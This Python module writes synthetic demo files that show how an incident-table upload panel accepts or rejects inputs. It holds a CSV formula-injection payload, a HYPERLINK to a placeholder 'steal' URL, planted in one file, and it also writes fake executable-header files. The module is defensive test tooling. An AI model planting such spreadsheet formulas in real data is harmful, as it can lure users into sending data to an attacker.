"""Small input files for the live demo: one good table and several hostile or wrong ones (all SYNTHETIC).

    python -m sentinelx_grc.demo_inputs --out demo_inputs

The files are for showing how the upload path reacts. They contain no real traffic.
"""
from __future__ import annotations

import argparse
from pathlib import Path

from . import demo

EVIL_FORMULA = '=HYPERLINK("http://example.invalid/steal","click")'


def write_demo_inputs(out_dir: str | Path) -> dict[str, str]:
    """Write the demo files and return {file name: what the panel should do with it}."""
    out = Path(out_dir)
    out.mkdir(parents=True, exist_ok=True)
    base = demo.make_demo_incidents()
    served = base.assign(predicted_family=base["family"]).drop(columns=["family"])
    served.to_csv(out / "01_served_ok.csv", index=False)

    evil = served.copy()
    top = evil["noisy_or"].idxmax()
    evil.loc[top, "predicted_family"] = EVIL_FORMULA
    evil.to_csv(out / "02_formula_injection.csv", index=False)

    base.to_csv(out / "03_ground_truth_only.csv", index=False)

    bad = served.copy()
    bad.loc[bad.index[0], "noisy_or"] = 1.7
    bad.to_csv(out / "04_probability_out_of_range.csv", index=False)

    (out / "05_not_really_a_csv.csv").write_bytes(b"MZ\x90\x00" + b"\x00" * 256)
    (out / "06_wrong_type.exe").write_bytes(b"MZ\x90\x00" + b"\x00" * 64)
    return {
        "01_served_ok.csv": "accepted; scored with the predicted family",
        "02_formula_injection.csv": "accepted; the formula is neutralised in the downloaded CSV (starts with an apostrophe)",
        "03_ground_truth_only.csv": "refused in serving mode (ground-truth family); scored only after the evaluation tick",
        "04_probability_out_of_range.csv": "rejected: probability outside [0, 1]",
        "05_not_really_a_csv.csv": "rejected: binary content",
        "06_wrong_type.exe": "rejected: only .csv is accepted",
    }


def main(argv: list[str] | None = None) -> int:
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--out", default="demo_inputs")
    args = ap.parse_args(argv)
    for name, expect in write_demo_inputs(args.out).items():
        print(f"{name:34} -> {expect}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())